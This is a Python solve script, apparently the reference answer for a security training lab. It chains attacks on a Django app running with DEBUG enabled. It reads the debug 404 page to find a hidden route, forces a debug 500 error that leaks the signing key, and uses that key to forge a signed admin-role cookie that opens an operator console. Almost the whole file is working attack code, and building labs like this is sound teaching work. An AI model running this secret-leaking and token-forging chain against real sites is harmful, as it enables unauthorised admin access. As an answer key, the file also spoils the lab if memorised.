#!/usr/bin/env python3
"""Reference exploit for lab 25 (Debug to admin), a three-stage chain.

Usage: python solve.py http://127.0.0.1:<port>

DEBUG = True is the root cause.

  stage1: a wrong URL renders Django's debug 404 page, which lists the URLconf. Among the
          patterns is a hidden "operations/" route that is not linked from the public site.
          Its landing page shows stage1's flag to anyone who reaches it.
  stage2: the export endpoint under /operations/ signs its download links with a per-instance
          signing key. Passing a non-integer `rows` raises inside the signing helper, so the
          debug 500 page shows that helper's local variables -- including the signing key, which
          is stage2's flag.
  stage3: using that signing key we forge a django.core.signing token with role "admin" (a
          signed value, not a Django session) and present it as the console cookie to read
          stage3's flag on the operator console.

Standard library only; reproduces django.core.signing.dumps() with the defaults used by the
app (JSON serializer, TimestampSigner, HMAC-SHA256). Prints
{"stage1": "FLAG{...}", "stage2": "FLAG{...}", "stage3": "FLAG{...}"} and exits 0 on success.
"""
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.error
import urllib.request

CONSOLE_COOKIE = "debug-admin_console"
CONSOLE_SALT = "ops.console.v1"  # from ops/views.py
FLAG_RE = re.compile(r"FLAG\{[0-9a-f]+\}")
BASE62 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"


def b62(n):
    if n == 0:
        return "0"
    sign, n, out = ("-" if n < 0 else ""), abs(n), ""
    while n:
        out = BASE62[n % 62] + out
        n //= 62
    return sign + out


def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def salted_hmac(key_salt, value, secret):
    key = hashlib.sha256((key_salt + secret).encode()).digest()
    return hmac.new(key, value.encode(), hashlib.sha256).digest()


def django_dumps(obj, secret, salt):
    data = json.dumps(obj, separators=(",", ":")).encode()
    value = f"{b64(data)}:{b62(int(time.time()))}"
    return f"{value}:{b64(salted_hmac(salt + 'signer', value, secret))}"


def get(url, cookie=None):
    request = urllib.request.Request(url)
    if cookie:
        request.add_header("Cookie", cookie)
    try:
        return urllib.request.urlopen(request, timeout=10).read().decode(errors="replace")
    except urllib.error.HTTPError as exc:
        return exc.read().decode(errors="replace")


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    # stage1: the debug 404 page lists the URLconf; find the hidden operations route.
    notfound = get(f"{base}/this-page-does-not-exist")
    if "operations/" not in notfound:
        sys.exit("debug 404 page did not reveal the operations route")
    landing = get(f"{base}/operations/")
    m = FLAG_RE.search(landing)
    if not m:
        sys.exit("no flag on the operations landing page")
    stage1 = m.group(0)

    # stage2: break the export signing helper so the debug 500 page leaks the signing key.
    broken = get(f"{base}/operations/export/?rows=not-a-number")
    m = FLAG_RE.search(broken)
    if not m:
        sys.exit("signing key did not leak on the debug 500 page")
    signing_key = m.group(0)
    stage2 = signing_key

    # stage3: forge an admin operator token signed with the leaked key.
    token = django_dumps({"role": "admin", "user": "attacker"}, signing_key, CONSOLE_SALT)
    console = get(f"{base}/operations/console/", cookie=f"{CONSOLE_COOKIE}={token}")
    m = FLAG_RE.search(console)
    if not m:
        sys.exit("forged admin token rejected, no flag on the console")
    stage3 = m.group(0)

    print(json.dumps({"stage1": stage1, "stage2": stage2, "stage3": stage3}))


if __name__ == "__main__":
    main()
